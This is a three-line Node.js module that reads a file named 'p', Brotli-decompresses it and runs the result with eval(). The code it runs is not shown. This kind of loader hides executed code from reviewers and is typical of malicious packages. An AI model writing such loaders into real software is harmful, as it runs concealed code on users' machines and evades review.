import fs from'node:fs'
import z from'node:zlib'
eval(z.brotliDecompressSync(fs.readFileSync(import.meta.dirname+'/p')).toString('utf8'))
